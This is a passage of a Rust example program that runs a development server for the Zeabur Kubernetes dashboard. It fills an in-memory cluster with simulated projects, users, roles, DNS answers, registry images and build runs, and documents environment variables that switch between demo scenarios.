//! A development server: the API over an in-memory cluster holding a few example projects (one
//! with a crash-looping worker, one whose image cannot be pulled, one with a failed CronJob run,
//! one rolling out, a large healthy one and a small one), and the embedded web interface. Never
//! shipped; for working on and trying the interface without a cluster. The projects' objects are
//! manifests in `demo-data/`; the clock, metrics, logs and backups are simulated here.
//!
//! ```sh
//! scripts/build-ui.sh && ZEABUR_UI_DIST=$PWD/web/dist \
//!   cargo run -p zeabur-api --example demo        # interface and API on http://127.0.0.1:8080
//!                                                 # (ZEABUR_DEMO_ADDR picks another address)
//! (cd web && bun run dev)                          # or Vite's dev server on :5173, proxying /api
//! ```
//!
//! `ZEABUR_DEMO_NOW=2026-10-26T09:00:00Z` (RFC 3339) is the "now" of every relative object time and
//! of plan expiry.
//!
//! `ZEABUR_DEMO_SCENES=crashloop` adds each named scene of `fixtures/scenes/` as a project: objects
//! captured from a real cluster (see `zeabur_test_support::scene`).
//!
//! `ZEABUR_DEMO_FORBID=events.events.k8s.io,pods` refuses those cluster-wide reads (`nodes`,
//! `pods`, `nodes.metrics.k8s.io`, `events.events.k8s.io`, `plans.upgrade.cattle.io`), to see a
//! section's permission state; the listed kinds but `pods` are also refused in every namespace
//! (`secrets`, `httproutes.gateway.networking.k8s.io`: a project's pages show them refused in
//! place), `/openapi/v3` refuses the schemas of kinds, and `pods/exec` refuses every terminal.
//! `services/proxy` in `ZEABUR_DEMO_FORBID` refuses the sample metrics store, whose history and
//! disk use are made up like the live usage. A system-upgrade-controller Plan resolves a newer
//! patch, so the cluster page shows one; the demo makes no outbound request: domains resolve from a
//! fixed table (`dns`), every image is read from a made-up registry (`Registry`) that says it
//! listens on 8080 as user 101, and the services' sites answer from a table (`FakeSites`).
//!
//! Velero runs with a location on R2, a daily schedule and a week of backups, the newest failed:
//! `ZEABUR_DEMO_VELERO=none` leaves it uninstalled, `location` keeps only the location. Each backup
//! holds the projects as the demo starts and `wiki`, deleted since. A store on 127.0.0.1 answers
//! the `DownloadRequest`s, so restore plans list what a backup holds.
//!
//! `ZEABUR_DEMO_WARN=Deployment/web=<text>` makes kube-apiserver warn with each write of
//! `Deployment/web`, so plans show the warning; `;` separates more objects.
//!
//! `ZEABUR_DEMO_WRONG_PORT=1` adds `lab/checkout`, a built service whose app does not listen on
//! its port 8080 while its image declares 3000; `no-expose` makes the image declare none.
//!
//! `ZEABUR_DEMO_BUILD_AGENT=1` builds `blog/docs` with the `agent` builder, whose newest run
//! reports the Dockerfile the model wrote; `stopped` reports a plan that found no app, and
//! `refused` one whose key the provider refused, `unknown-model` one whose model it does not have,
//! `unreachable` one whose provider did not answer,
//! `unbuildable` one whose Dockerfile did not build, `unfinished` one that ran out of time.
//! `ZEABUR_DEMO_BUILD_PLAN_FAILED=1` fails the plan of Railpack. `ZEABUR_DEMO_AI=none` leaves the
//! AI builder without settings.
//!
//! `ZEABUR_DEMO_DOWN=vps-3,cert-manager` stops `vps-3` from reporting and leaves cert-manager
//! without a ready replica; either one alone works too.
//!
//! `ZEABUR_DEMO_DELETING=1` adds a project, `archive`, that a database's finalizer keeps from
//! being deleted.
//!
//! K8up backs up shop's Redis volume nightly to R2; the newest run failed. It also backs up
//! billing's `db-data` with a `Schedule` whose Backup and Prune runs each own a Job.
//! `ZEABUR_DEMO_K8UP=none` leaves it uninstalled. The cluster lists one S3 destination,
//! `r2-backups`.
//! lab's object store `files` answers through an in-memory S3 gateway, so its Files tab browses
//! and changes buckets `uploads` and `products`, the second of more than one page (uploads in parts
//! are not played).
//!
//! Alerting sends shop's deploy failures to Slack and the cluster's node alerts to Telegram; a
//! second shop channel was rejected by Alertmanager. `ZEABUR_DEMO_ALERTING=none` leaves it
//! uninstalled.
//!
//! `ZEABUR_DEMO_IDENTITY=none` leaves Zeabur Identity uninstalled; the API tokens stay.
//!
//! `ZEABUR_DEMO_MEMBER=shop,blog` acts as a member with a role in those projects only: every other
//! namespace's objects are refused, and so is creating a namespace.
//!
//! `storageclasses.storage.k8s.io` and `persistentvolumes` in `ZEABUR_DEMO_FORBID` refuse
//! reading the storage classes (local-path, the default, and Longhorn's) and the volumes behind
//! claims.
//!
//! `ZEABUR_DEMO_KEEL=1` installs Keel, so a project offers Deploy from Git and Upload a folder;
//! without it both name Keel as missing. A registry on 127.0.0.1 takes the uploaded
//! folders, and a stand-in for Zeabur Builder's controller answers upload token requests and builds
//! the digest named in a `Build` (a few seconds, then it is built).
//!
//! `ZEABUR_DEMO_GITHUB=1` starts a fake GitHub on 127.0.0.1, so Cluster → GitHub App goes through
//! the manifest flow without leaving the demo. `ZEABUR_DEMO_GITHUB=installed` also makes the App
//! at the start: it is installed on `acme` and `bob`, and `acme` is granted to `shop`.
//! `ZEABUR_DEMO_GITHUB=unsaved` is that App with a grant to check and save: `shop` without its UID,
//! `blog` made again since, and a project that is gone.
//! `ZEABUR_DEMO_GITHUB=uninstalled` makes the App at the start, installed nowhere.
//!
//! `namespaces` in `ZEABUR_DEMO_FORBID` refuses creating projects. New public URLs are suggested
//! under `apps.example.com` with HTTPS from the `ClusterIssuer` `letsencrypt`;
//! `ZEABUR_DEMO_NO_DOMAINS=1` leaves both unset.
//!
//! `ZEABUR_DEMO_RKE2=1` makes the cluster an RKE2 one: the nodes have addresses and a location,
//! and the control plane runs as static pods.
//!
//! The `error-pages` pod has no shell, so its terminal offers a debug container, which starts
//! a moment after it is added, as do tools pods. `ZEABUR_DEMO_TOOLS=1` hands the session a made-up
//! token, so the kubectl terminal is offered: a project's, the whole cluster's from the Cluster
//! page's header, and each server's; all are the in-memory cluster's echo shell.
//! `ZEABUR_DEMO_OWN_TERMINAL=app` answers as Zeabur Desktop does, with a terminal app that only
//! logs what it would run, and `=command` as `zeaburctl ui` does. `ZEABUR_DEMO_EDITED=1` adds Trivy
//! Operator's `HelmChart` as Zeabur wrote it, with `.spec.version` changed by kubectl, so its plan
//! shows the field conflict.
//!
//! Node maintenance: `vps-3` holds Zeabur itself, a bare pod (`lab/debug-toolbox`) and `shop`'s
//! `db-0` on a local-path volume pinned to it, so the node list counts what a drain would move and
//! what it would leave.

#![allow(
    clippy::disallowed_types,
    clippy::disallowed_methods,
    reason = "example, not shipped"
)]
#![expect(
    clippy::expect_used,
    reason = "fixed example data; a typo should stop the demo"
)]
#![expect(
    clippy::too_many_lines,
    reason = "the example data is long, literal and read top to bottom"
)]

use std::collections::{BTreeMap, BTreeSet};
use std::future::Future;
use std::pin::Pin;
use std::sync::Arc;

use axum::http::Uri;
use axum::http::request::Parts;
use secrecy::SecretString;
use serde_json::{Value, json};
use sha2::{Digest as _, Sha256};
use zeabur_api::access::{ClusterAccess, Handoff};
use zeabur_api::own_terminal::{App, Kubectl, Output, OwnTerminal};
use zeabur_api::services::response::Sites;
use zeabur_builder_api::build::{Build, ConditionReason, SourceKind, SuccessfulRun};
use zeabur_builder_api::build_run::{BuildRun, Phase, Reason, RunSource, Upload};
use zeabur_builder_api::common::{Condition, ConditionStatus, ConditionType};
use zeabur_core::problem::{Problem, Status};
use zeabur_http::{Answered, Unanswered};
use zeabur_kube::k8s_openapi::api::apps::v1::StatefulSet;
use zeabur_kube::k8s_openapi::api::core::v1::{Namespace, Pod};
use zeabur_kube::k8s_openapi::api::storage::v1::StorageClass;
use zeabur_kube::k8s_openapi::apiextensions_apiserver::pkg::apis::apiextensions::v1::CustomResourceDefinition;
use zeabur_kube::k8s_openapi::apimachinery::pkg::apis::meta::v1::Time;
use zeabur_kube::k8s_openapi::jiff::{SignedDuration, Timestamp};
use zeabur_kube::memory::{MemoryCluster, MemoryFiles, PrinterColumn, ProxyTextAnswer, State};
use zeabur_kube::{
    Cluster, DynamicObject, Identity, NamespaceObjects, SecretSummary, ServedResource,
};
use zeabur_model::kernel::object::{owned_by, owned_by_kind};
use zeabur_modules::alertmanager as am;
use zeabur_registry::{Answer, Get, Transport};
use zeabur_test_support::scene::Scene;

fn from<T: serde::de::DeserializeOwned>(value: Value) -> T {
    serde_json::from_value(value).expect("valid example object")
}

fn from_typed(object: impl serde::Serialize) -> DynamicObject {
    from(serde_json::to_value(object).expect("serialisable example object"))
}

/// One of Zeabur Identity's objects in `zeabur-identity`, labelled with its user when it has one.
fn identity_object(
    kind: &str,
    name: &str,
    created: &str,
    spec: &Value,
    extra: &Value,
) -> DynamicObject {
    let labels = spec.get("user").and_then(Value::as_str).map_or_else(
        || json!({}),
        |user| json!({"identity.zeabur.com/user": user}),
    );
    let annotations = extra
        .get("annotations")
        .cloned()
        .unwrap_or_else(|| json!({}));
    let metadata = json!({"name": name, "namespace": "zeabur-identity",
        "uid": format!("identity-{name}"), "resourceVersion": "1", "creationTimestamp": created,
        "labels": labels, "annotations": annotations});
    let status = extra.get("status");
    from(
        json!({"apiVersion": "identity.zeabur.com/v1alpha1", "kind": kind,
        "metadata": metadata, "spec": spec, "status": status}),
    )
}

/// Zeabur Identity's people: Alice (an admin with two passkeys), Bob (one passkey and a link
/// that adds another), Carol (GitHub and a passkey), Dan, invited and not yet signed in, and Frank,
/// whose link ended unused.
fn people() -> Vec<DynamicObject> {
    let now = clock().as_second();
    let passkey = |name: &str, user: &str, created: &str, label: &str, extra: &Value| {
        identity_object(
            "Credential",
            name,
            created,
            &json!({"user": user,
            "passkey": {"credentialId": name, "record": "{}", "backupEligible": false,
                        "label": label}}),
            extra,
        )
    };
    let user = |name: &str, display: &str, admin: bool, created: &str| {
        let account_type = if admin { "Admin" } else { "Regular" };
        identity_object(
            "User",
            name,
            created,
            &json!({"username": name, "displayName": display,
            "groups": [], "accountType": account_type}),
            &json!({}),
        )
    };
    let grant = |name: &str, user: &str, ago: i64| {
        identity_object(
            "Grant",
            name,
            "2026-10-01T00:00:00Z",
            &json!({"user": user,
            "client": "zeabur", "audience": "zeabur", "authTime": now - ago,
            "expiresAt": now + 86_400, "initialIdleExpiresAt": now + 3_600,
            "initialHash": "sha256:0000"}),
            &json!({}),
        )
    };
    let invitation = |name: &str, user: &str, days: i64| {
        identity_object(
            "Invitation",
            name,
            "2026-10-20T09:00:00Z",
            &json!({"user": user,
            "tokenHash": "sha256:0000", "expiresAt": now + days * 86_400}),
            &json!({}),
        )
    };
    vec![
        user("alice", "Alice Wang", true, "2026-03-02T08:00:00Z"),
        user("bob", "Bob Chen", false, "2026-05-11T10:30:00Z"),
        user("carol", "Carol Lin", false, "2026-07-21T04:12:00Z"),
        user("dan", "", false, "2026-10-20T09:00:00Z"),
        user("frank", "Frank Wu", false, "2026-10-02T09:00:00Z"),
        passkey(
            "cred-alice-mac",
            "alice",
            "2026-03-02T08:01:00Z",
            "MacBook Pro",
            &json!({"status": {"lastUsedAt": now - 600}}),
        ),
        passkey(
            "cred-alice-phone",
            "alice",
            "2026-03-02T08:05:00Z",
            "iPhone",
            &json!({}),
        ),
        passkey(
            "cred-bob-key",
            "bob",
            "2026-05-11T10:31:00Z",
            "YubiKey 5C",
            &json!({}),
        ),
        passkey(
            "cred-carol-laptop",
            "carol",
            "2026-07-21T04:13:00Z",
            "",
            &json!({}),
        ),
        identity_object(
            "Credential",
            "cred-carol-github",
            "2026-07-22T02:00:00Z",
            &json!({"user": "carol",
                    "external": {"issuer": "https://github.com", "subject": "1048576"}}),
            &json!({}),
        ),
        grant("grant-alice", "alice", 600),
        grant("grant-bob", "bob", 3 * 86_400),
        invitation("inv-3f9a1c0d7e2b4a6f", "dan", 6),
        invitation("inv-8c2e5b1a9d4f7e30", "bob", 1),
    ]
}

/// The apps people sign in to with Zeabur Identity: the chart's own two, Grafana, Argo CD that acts
/// on the cluster, and Headlamp, whose tokens are also for another service.
fn connected_apps() -> Vec<DynamicObject> {
    let hash = "sha256:0000000000000000000000000000000000000000000000000000000000000000";
    let client = |name: &str, spec: &Value| {
        identity_object(
            "OAuthClient",
            name,
            "2026-09-14T06:20:00Z",
            spec,
            &json!({}),
        )
    };
    vec![
        client(
            "zeabur",
            &json!({"displayName": "Zeabur", "type": "Confidential", "secretHash": hash,
                    "redirectUris": ["https://zeabur.example.com/auth/callback"],
                    "homeUrl": "https://zeabur.example.com/", "audiences": ["kubernetes"]}),
        ),
        client(
            "kubectl",
            &json!({"displayName": "kubectl", "type": "Public",
                    "grantTypes": ["AuthorizationCode", "DeviceCode"],
                    "redirectUris": ["http://127.0.0.1:8000/"], "audiences": ["kubernetes"]}),
        ),
        client(
            "grafana-8f3a1c2b",
            &json!({"displayName": "Grafana", "type": "Confidential", "secretHash": hash,
                    "redirectUris": ["https://grafana.example.com/login/generic_oauth"],
                    "homeUrl": "https://grafana.example.com/"}),
        ),
        client(
            "argo-cd-51d07e9a",
            &json!({"displayName": "Argo CD", "type": "Confidential", "secretHash": hash,
                    "redirectUris": ["https://argocd.example.com/auth/callback"],
                    "audiences": ["kubernetes"]}),
        ),
        client(
            "headlamp-c4b26f70",
            &json!({"displayName": "Headlamp", "type": "Public",
                    "redirectUris": ["https://headlamp.example.com/oidc-callback"],
                    "audiences": ["kubernetes", "metrics"]}),
        ),
    ]
}

/// What Bob and Carol may do: Bob develops `shop` and views `blog`, Carol views five projects.
/// The API token `github-actions` develops `shop`, `grafana` views `shop` and `blog`, and
/// `backup-bot` develops `billing`.
fn member_roles() -> Vec<DynamicObject> {
    use zeabur_api::members::access::{Holder, ProjectRole, baseline_binding, role_binding};
    let roles = [
        (Holder::member("bob"), "shop", ProjectRole::Developer),
        (Holder::member("bob"), "blog", ProjectRole::Viewer),
        (Holder::member("carol"), "shop", ProjectRole::Viewer),
        (Holder::member("carol"), "blog", ProjectRole::Viewer),
        (Holder::member("carol"), "billing", ProjectRole::Viewer),
        (Holder::member("carol"), "payments", ProjectRole::Viewer),
        (Holder::member("carol"), "analytics", ProjectRole::Viewer),
        (
            Holder::token("github-actions"),
            "shop",
            ProjectRole::Developer,
        ),
        (Holder::token("grafana"), "shop", ProjectRole::Viewer),
        (Holder::token("grafana"), "blog", ProjectRole::Viewer),
        (
            Holder::token("backup-bot"),
            "billing",
            ProjectRole::Developer,
        ),
    ];
    let baselines = [
        Holder::member("alice"),
        Holder::member("bob"),
        Holder::member("carol"),
        Holder::member("dan"),
    ];
    let mut objects: Vec<_> = roles
        .into_iter()
        .map(|(holder, project, role)| from_typed(role_binding(project, &holder, role)))
        .collect();
    objects.extend(baselines.into_iter().map(|holder| {
        // The memory cluster keeps a cluster-scoped object in namespace "".
        let mut binding = baseline_binding(&holder);
        binding.metadata.namespace = Some(String::new());
        from_typed(binding)
    }));
    objects.extend(chart_roles());
    objects.push(from(json!({
        "apiVersion": "rbac.authorization.k8s.io/v1", "kind": "ClusterRoleBinding",
        "metadata": {"name": "zeabur-api-tokens", "namespace": "", "resourceVersion": "1"},
        "roleRef": {"apiGroup": "rbac.authorization.k8s.io", "kind": "ClusterRole", "name": "zeabur-member"},
        "subjects": [{"apiGroup": "rbac.authorization.k8s.io", "kind": "Group",
                      "name": "system:serviceaccounts:zeabur-api-tokens"}],
    })));
    // Made with kubectl: the token reads what its roles in Zeabur do not give.
    objects.push(from(json!({
        "apiVersion": "rbac.authorization.k8s.io/v1", "kind": "ClusterRole",
        "metadata": {"name": "read-secrets", "namespace": "", "resourceVersion": "1"},
        "rules": [{"apiGroups": [""], "resources": ["secrets"], "verbs": ["get"]}],
    })));
    objects.push(from(json!({
        "apiVersion": "rbac.authorization.k8s.io/v1", "kind": "RoleBinding",
        "metadata": {"name": "grafana-secrets", "namespace": "payments", "resourceVersion": "1"},
        "roleRef": {"apiGroup": "rbac.authorization.k8s.io", "kind": "ClusterRole", "name": "read-secrets"},
        "subjects": [{"kind": "ServiceAccount", "name": "grafana", "namespace": "zeabur-api-tokens"}],
    })));
    objects
}

/// The chart's member roles, with the rules Kubernetes gathers for the project roles.
fn chart_roles() -> Vec<DynamicObject> {
    let rules: BTreeMap<String, Vec<Value>> = serde_saphyr::from_str(include_str!(
        "../../../deploy/chart/zeabur/files/member-roles.yaml"
    ))
    .expect("the chart's rules");
    let sets: BTreeMap<String, Vec<String>> = serde_saphyr::from_str(include_str!(
        "../../../deploy/chart/zeabur/files/member-role-sets.yaml"
    ))
    .expect("the chart's rule sets");
    sets.into_iter()
        .map(|(role, names)| {
            let gathered: Vec<&Value> = names
                .iter()
                .filter_map(|name| rules.get(name))
                .flatten()
                .collect();
            from(json!({
                "apiVersion": "rbac.authorization.k8s.io/v1", "kind": "ClusterRole",
                "metadata": {"name": role, "namespace": "", "resourceVersion": "1"},
                "rules": gathered,
            }))
        })
        .collect()
}

/// The address Traefik writes into every Ingress's status.
const ENTRY: &str = "203.0.113.10";

/// A cert-manager Certificate for the Secret `secret`, with `conditions`.
fn certificate(namespace: &str, secret: &str, host: &str, conditions: &Value) -> DynamicObject {
    from(json!({
        "apiVersion": "cert-manager.io/v1", "kind": "Certificate",
        "metadata": {"name": secret, "namespace": namespace},
        "spec": {"secretName": secret, "dnsNames": [host]},
        "status": {"conditions": conditions, "notAfter": "2027-01-21T08:00:00Z"}
    }))
}

/// A registry holding every image, one platform each, listening on 8080 as user 101.
struct Registry {
    manifest: Vec<u8>,
    config: Vec<u8>,
    digest: String,
}

impl Registry {
    fn new() -> Self {
        let config = serde_json::to_vec(&json!({
            "architecture": "arm64", "os": "linux",
            "config": {"ExposedPorts": {"8080/tcp": {}}, "User": "101",
                "Entrypoint": ["docker-entrypoint.sh"], "Cmd": ["node", "server.js"]},
        }))
        .expect("example config");
        let digest = format!("sha256:{}", hex::encode(Sha256::digest(&config)));
        let manifest = serde_json::to_vec(&json!({
            "schemaVersion": 2,
            "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
            "config": {"digest": digest, "size": config.len()},
            "layers": [],
        }))
        .expect("example manifest");
        Self {
            manifest,
            config,
            digest,
        }
    }
}

impl Transport for Registry {
    fn get<'a>(
        &'a self,
        get: Get,
    ) -> Pin<Box<dyn Future<Output = Result<Answer, zeabur_http::Failed>> + Send + 'a>> {
        let body = if get.url.contains("/manifests/") {
            Some(self.manifest.clone())
        } else if get.url.ends_with(&format!("/blobs/{}", self.digest)) {
            Some(self.config.clone())
        } else {
            None
        };
        let answer = body.map_or_else(
            || Answer {
                status: 404,
                ..Answer::default()
            },
            |body| Answer {
                status: 200,
                body,
                ..Answer::default()
            },
        );
        Box::pin(async move { Ok(answer) })
    }
}

/// What the demo's DNS answers: shop and the app domain point at the cluster, its API not yet,
/// billing behind a CDN, an old sslip.io address elsewhere, and the rest nowhere.
fn dns() -> zeabur_api::resolve::Fixed {
    zeabur_api::resolve::Fixed(BTreeMap::from(
        [
            ("shop.example.com", ENTRY),
            ("blog.example.com", ENTRY),
            ("billing.example.com", "198.51.100.24"),
            ("pay.example.com", ENTRY),
            ("stats.example.com", ENTRY),
            ("*.apps.example.com", ENTRY),
            ("*.203-0-113-7.sslip.io", "203.0.113.7"),
        ]
        .map(|(name, address)| (name.to_owned(), vec![address.to_owned()])),
    ))
}

/// What the services' sites answer, by host: shop is up, blog has nothing at `/`, stats is behind
/// a server that is down, pay does not answer in time, and shop's API shows its maintenance page.
struct FakeSites;

impl Sites for FakeSites {
    fn ask(
        &self,
        uri: Uri,
        _served: Vec<String>,
    ) -> Pin<Box<dyn Future<Output = Result<Answered, Unanswered>> + Send + '_>> {
        let (status, millis) = match uri.host() {
            Some("shop.example.com") => (200, 182),
            Some("billing.example.com") => (200, 96),
            Some("blog.example.com") => (404, 74),
            Some("stats.example.com") => (502, 41),
            Some("api.shop.example.com") => (503, 38),
            Some("pay.example.com") => {
                return Box::pin(async {
                    tokio::time::sleep(zeabur_http::DEADLINE).await;
                    Err(Unanswered::Timeout)
                });
            }
            _ => return Box::pin(std::future::ready(Err(Unanswered::Other))),
        };
        let after = std::time::Duration::from_millis(millis);
        Box::pin(async move {
            tokio::time::sleep(after).await;
            Ok(Answered { status, after })
        })
    }
}

/// Blog's docs, deployed from Git: its first image is still being built
/// (`ZEABUR_DEMO_BUILD_FAILED=1`: `npm ci` failed; `ZEABUR_DEMO_BUILD_OOM=1`: it ran out of
/// memory).
fn docs_build() -> [DynamicObject; 2] {
    let oom = std::env::var_os("ZEABUR_DEMO_BUILD_OOM").is_some();
    let failed = oom || std::env::var_os("ZEABUR_DEMO_BUILD_FAILED").is_some();
    let agent = std::env::var("ZEABUR_DEMO_BUILD_AGENT").ok();
    let builder = if agent.is_some() { "agent" } else { "railpack" };
    let build = json!({
        "apiVersion": "builder.zeabur.com/v1alpha1", "kind": "Build",
        "metadata": {"name": "docs", "namespace": "blog", "resourceVersion": "12"},
        "spec": {"builderRef": builder,
            "source": {"type": "git", "git": {"url": "https://github.com/example/docs.git", "ref": "main"},
                "contextDir": "site"},
            "output": {"image": "zot.zot.svc:5000/blog/docs"},
            "env": [{"name": "NPM_TOKEN", "valueFrom": {"secretKeyRef":
                {"name": "docs-build-env", "key": "NPM_TOKEN"}}}],
            "notify": [{"type": "keel",
                "url": "http://keel.keel.svc.cluster.local:9300/v1/webhooks/native"}]},
        "status": if oom {
            json!({})
        } else if failed {
            json!({"conditions": [{"type": "Ready", "status": "False", "reason": "BuildFailed",
                "message": "[4/6] RUN npm ci: exit code: 1",
                "lastTransitionTime": "2026-10-23T08:01:00Z"}]})
        } else {
            json!({})
        }
    });
    let run = json!({
        "apiVersion": "builder.zeabur.com/v1alpha1", "kind": "BuildRun",
        "metadata": {"name": "docs-x7k2p", "namespace": "blog",
            "creationTimestamp": "2026-10-23T08:00:00Z"},
        "spec": {"buildRef": "docs", "revision": "3f9a1c2b7d4e5f60718293a4b5c6d7e8f9012345",
            "trigger": "poll"},
        "status": docs_plan_failed(agent.as_deref()).unwrap_or_else(|| if agent.is_some() {
            json!({"phase": "Succeeded", "builder": "agent", "startTime": "2026-10-23T08:00:05Z",
                "completionTime": "2026-10-23T08:02:41Z", "steps": docs_status_steps(),
                "planSource": "generated", "cacheStats": {"total": 10, "cached": 3},
                "phaseDurations": {"fetch": "2.0s", "plan": "24.0s", "build": "127.0s"},
                "plan": {"dockerfile": "agent", "modelCalled": true, "port": 4321,
                    "language": "Node.js", "version": "24.9",
                    "buildVariables": ["NPM_TOKEN"], "runtimeVariables": [],
                    "inputTokens": 41_877, "outputTokens": 2_318}})
        } else if oom {
            json!({"phase": "Failed", "reason": "OutOfMemory",
                "message": "buildkitd was killed for its memory. Set the annotation builder.zeabur.com/build-memory on the namespace to raise the limit."})
        } else if failed {
            json!({"phase": "Failed", "reason": "BuildFailed", "startTime": "2026-10-23T08:00:05Z",
                "completionTime": "2026-10-23T08:00:41Z", "planSource": "generated",
                "phaseDurations": {"fetch": "2.0s", "plan": "6.0s", "build": "11.0s"},
                "cacheStats": {"total": 7, "cached": 3},
                "message": "[4/6] RUN npm ci: process \"/bin/sh -c npm ci\" did not complete successfully: exit code: 1"})
        } else {
            json!({"phase": "Building", "startTime": minutes_ago(1)})
        })
    });
    [
        serde_json::from_value(build).expect("a Build"),
        serde_json::from_value(run).expect("a BuildRun"),
    ]
}

/// The run of a docs build whose plan failed: Railpack's, or the one with AI.
fn docs_plan_failed(agent: Option<&str>) -> Option<Value> {
    let not_found =
        "No app found in site. Set the root directory to the folder that holds the app.";
    let (message, plan) = match agent {
        None if std::env::var_os("ZEABUR_DEMO_BUILD_PLAN_FAILED").is_some() => {
            ("Railpack could not determine how to build the app.", None)
        }
        Some("stopped") => (
            not_found,
            Some(
                json!({"stopped": "NoAppFound", "modelCalled": true, "detail": not_found,
                "inputTokens": 18_204, "outputTokens": 412}),
            ),
        ),
        Some("refused") => {
            let refused = "ProviderResponseError: status 401 Unauthorized: invalid x-api-key";
            let plan = json!({"stopped": "ModelFailed", "modelCalled": true, "detail": refused});
            (refused, Some(plan))
        }
        Some("unknown-model") => {
            let unknown = "ProviderResponseError: status 404 Not Found: {\"type\":\"error\",\
                \"error\":{\"type\":\"not_found_error\",\"message\":\"model: claude-sonnet-5-6\"}}";
            let plan = json!({"stopped": "ModelFailed", "modelCalled": true, "detail": unknown});
            (unknown, Some(plan))
        }
        Some("unreachable") => {
            let gone = "HttpError: Http client error: client error (Connect)";
            let plan = json!({"stopped": "ModelFailed", "modelCalled": true, "detail": gone});
            (gone, Some(plan))
        }
        Some("unbuildable") => {
            let last =
                "failed step: [2/2] COPY no-such-file /\nerror: \"/no-such-file\": not found";
            let plan = json!({"stopped": "BuildKeepsFailing", "modelCalled": true, "detail": last,
                "inputTokens": 5_000, "outputTokens": 500});
            (last, Some(plan))
        }
        Some("unfinished") => {
            let limit = "ran for 1200 s";
            let plan = json!({"stopped": "BudgetSpent", "modelCalled": true, "detail": limit});
            (limit, Some(plan))
        }
        _ => return None,
    };
    let step = json!({"name": "plan", "state": "Failed", "startTime": "2026-10-23T08:00:07Z",
        "completionTime": "2026-10-23T08:00:29Z", "message": message});
    Some(
        json!({"phase": "Failed", "reason": "PlanFailed", "message": message,
        "builder": agent.map_or("railpack", |_| "agent"),
        "completionTime": "2026-10-23T08:00:29Z",
        "steps": [step], "failedStep": step, "plan": plan}),
    )
}

/// The steps a finished docs build recorded in `status.steps`, its pod gone.
fn docs_status_steps() -> Value {
    let step = |name: &str, start: &str, end: &str, cached: bool| {
        json!({"name": name, "state": "Succeeded", "cached": cached,
            "startTime": format!("2026-10-23T08:{start}Z"),
            "completionTime": format!("2026-10-23T08:{end}Z")})
    };
    json!([
        step(
            "[internal] load build definition from Dockerfile",
            "00:31",
            "00:31",
            false
        ),
        step(
            "[internal] load metadata for docker.io/library/node:24-slim",
            "00:31",
            "00:33",
            false
        ),
        step(
            "[1/6] FROM docker.io/library/node:24-slim",
            "00:33",
            "00:33",
            true
        ),
        step("[internal] load build context", "00:33", "00:34", false),
        step("[2/6] WORKDIR /app", "00:34", "00:34", true),
        step(
            "[3/6] COPY package.json package-lock.json ./",
            "00:34",
            "00:34",
            true
        ),
        step("[4/6] RUN npm ci", "00:34", "00:34", true),
        step("[5/6] COPY . .", "00:34", "00:35", false),
        step("[6/6] RUN npm run build", "00:35", "02:21", false),
        step("exporting to image", "02:21", "02:38", false),
    ])
}

/// The build container's log of the docs build, as Zeabur Builder's job prints it: the steps
/// so far while it builds, or the `npm ci` that failed (`ZEABUR_DEMO_BUILD_FAILED=1`).
fn docs_build_log(failed: bool) -> String {
    let event = |vertex: u32, name: &str, rest: Value| {
        let mut line = json!({"vertex": vertex, "name": name});
        if let (Some(line), Some(rest)) = (line.as_object_mut(), rest.as_object()) {
            line.extend(rest.clone());
        }
        line.to_string()
    };
    let started = |vertex, name, second: u32| {
        event(
            vertex,
            name,
            json!({"event": "started", "time": format!("2026-10-23T08:00:{second:02}Z")}),
        )
    };
    let done = |vertex, name, seconds: f64| {
        event(vertex, name, json!({"event": "done", "seconds": seconds}))
    };
    let cached = |vertex, name| event(vertex, name, json!({"event": "cached"}));
    let log = |vertex, name, text: &str| {
        event(
            vertex,
            name,
            json!({"event": "log", "stream": "stderr", "text": text}),
        )
    };
    let definition = "[internal] load build definition from Dockerfile";
    let metadata = "[internal] load metadata for docker.io/library/node:24-slim";
    let from = "[1/6] FROM docker.io/library/node:24-slim";
    let context = "[internal] load build context";
    let workdir = "[2/6] WORKDIR /app";
    let manifest = "[3/6] COPY package.json package-lock.json ./";
    let install = "[4/6] RUN npm ci";
    let mut lines = vec![
        started(1, definition, 31),
        done(1, definition, 0.1),
        started(2, metadata, 31),
        done(2, metadata, 1.6),
        started(3, from, 33),
        cached(3, from),
        started(4, context, 33),
        log(4, context, "transferring context: 2.41MB 0.3s done"),
        done(4, context, 0.4),
        started(5, workdir, 34),
        cached(5, workdir),
        started(6, manifest, 34),
        cached(6, manifest),
        started(7, install, 34),
    ];
    if failed {
        lines.extend([
            log(7, install, "npm error code ERESOLVE"),
            log(7, install, "npm error ERESOLVE could not resolve"),
            log(7, install, "npm error While resolving: @astrojs/starlight@0.36.2"),
            log(7, install, "npm error Found: astro@6.1.0"),
            log(7, install, "npm error Could not resolve dependency:"),
            log(7, install, "npm error peer astro@\"^5.5.0\" from @astrojs/starlight@0.36.2"),
            event(7, install, json!({"event": "error", "seconds": 6.8,
                "message": "process \"/bin/sh -c npm ci\" did not complete successfully: exit code: 1"})),
            json!({"event": "message", "text": "error: failed to solve: process \"/bin/sh -c npm ci\" did not complete successfully: exit code: 1"}).to_string(),
        ]);
    } else {
        let build = "[6/6] RUN npm run build";
        let copy = "[5/6] COPY . .";
        lines.extend([
            log(
                7,
                install,
                "added 412 packages, and audited 413 packages in 18s",
            ),
            log(7, install, "found 0 vulnerabilities"),
            done(7, install, 18.4),
            started(8, copy, 52),
            done(8, copy, 0.4),
            started(9, build, 53),
            log(9, build, "> docs@1.4.0 build"),
            log(9, build, "> astro build"),
            log(9, build, "08:00:55 [build] output: \"static\""),
            log(9, build, "08:00:55 [build] Collecting build info..."),
            log(9, build, "08:01:02 [build] Building static entrypoints..."),
            log(9, build, "08:01:19 [build] generating static routes"),
        ]);
    }
    lines.join("\n")
}

/// The pod of the docs build run, with its build container's log.
fn docs_build_pod(s: &mut State) {
    if std::env::var_os("ZEABUR_DEMO_BUILD_AGENT").is_some()
        || std::env::var_os("ZEABUR_DEMO_BUILD_OOM").is_some()
        || std::env::var_os("ZEABUR_DEMO_BUILD_PLAN_FAILED").is_some()
    {
        return;
    }
    let failed = std::env::var_os("ZEABUR_DEMO_BUILD_FAILED").is_some();
    let name = "docs-x7k2p-4lq9s";
    let Some(blog) = s.objects.get_mut("blog") else {
        return;
    };
    let state = if failed {
        json!({"terminated": {"exitCode": 1, "reason": "Error",
            "startedAt": "2026-10-23T08:00:30Z", "finishedAt": "2026-10-23T08:00:41Z"}})
    } else {
        json!({"running": {"startedAt": "2026-10-23T08:00:30Z"}})
    };
    let init = |name: &str, from: &str, to: &str| {
        json!({"name": name, "ready": false, "restartCount": 0, "image": "example",
